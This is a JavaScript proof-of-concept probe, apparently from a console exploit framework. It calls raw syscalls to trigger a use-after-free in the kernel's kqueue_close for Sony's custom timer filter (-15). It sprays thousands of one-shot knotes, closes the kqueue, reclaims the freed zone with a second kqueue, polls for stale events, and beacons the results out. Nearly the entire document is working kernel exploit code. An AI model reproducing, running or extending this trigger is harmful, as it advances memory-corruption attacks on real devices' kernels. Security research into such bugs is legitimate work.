// probe368 — EVFILT -15 (Sony kq hrt) teardown UAF via kqueue_close.
// R0 kqueue()
// R1 kevent(kq, N x {-15, EV_ADD|EV_ONESHOT, ident, data=&tsPast(-1s)})
// R2 close(kq)                    (frees hook+knote without taskqueue_drain)
// R3 kqueue2 + M x {-15, 99s}     (reclaim; knote zone reuse)
// R4/R5 non-blocking polls: an early event on a 99s knote = stale task ran
//      on a reclaimed knote -> UAF confirmed (benign oracle)
const SYS = { kqueue: 362, kevent: 363, close: 6 };
const N = 4096, M = 64;
let ch = 0, ch2 = 0, tsPast = 0, tsLong = 0, evbuf = 0, zero = 0;
let kq = -1, kq2 = -1, n1 = -2, cr = -2, n2 = -2, nev1 = -2, nev2 = -2, nev3 = -2;
function poc_prepare() {
  ch = malloc(N * 0x20); ch2 = malloc(M * 0x20);
  tsPast = malloc(16); tsLong = malloc(16); evbuf = malloc(M * 0x20); zero = malloc(16);
  write64(tsPast, 0xffffffffffffffffn); write64(tsPast + 8, 0n);   // {-1, 0}
  write64(tsLong, 99n); write64(tsLong + 8, 0n);                   // {99, 0}
  write64(zero, 0n); write64(zero + 8, 0n);
  globalThis.POC_ROUNDS = 8;
  globalThis.PROBE_OUTPUTS = [];
}
function fillkev(base, count, ident0, ts) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1); // filter=-15 (0xfff1), flags=0x11 (EV_ADD|EV_ONESHOT)
    write32(b + 0xc, 0);
    write64(b + 0x10, ts);
    write64(b + 0x18, 0n);
  }
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueue' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    fillkev(ch, N, 0x1000, tsPast);
    return [{ rax: SYS.kevent, address: t.syscall_wrapper, args: [kq, ch, N, 0, 0, 0], tag: 'arm1' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) return [{ rax: SYS.close, address: t.syscall_wrapper, args: [kq], tag: 'close1' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 3) return [{ rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueue2' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 4) {
    fillkev(ch2, M, 0x7000, tsLong);
    return [{ rax: SYS.kevent, address: t.syscall_wrapper, args: [kq2, ch2, M, 0, 0, 0], tag: 'arm2' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 5) return [{ rax: SYS.kevent, address: t.syscall_wrapper, args: [kq2, 0, 0, evbuf, M, zero], tag: 'poll1' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 6) return [{ rax: SYS.kevent, address: t.syscall_wrapper, args: [kq2, 0, 0, evbuf, M, zero], tag: 'poll2' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ rax: SYS.kevent, address: t.syscall_wrapper, args: [kq2, 0, 0, evbuf, M, zero], tag: 'poll3' }, { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { kq = num(v[1]); return false; }
  if (R === 1) { n1 = num(v[1]); return false; }
  if (R === 2) { cr = num(v[1]); return false; }
  if (R === 3) { kq2 = num(v[1]); return false; }
  if (R === 4) { n2 = num(v[1]); return false; }
  if (R === 5) { nev1 = num(v[1]); return false; }
  if (R === 6) { nev2 = num(v[1]); return false; }
  nev3 = num(v[1]);
  return true;
}
function poc_finish() {
  beacon('P369', `kq=${kq}|arm1=${n1}|close=${cr}|kq2=${kq2}|arm2=${n2}|poll1=${nev1}|poll2=${nev2}|poll3=${nev3}`);
}
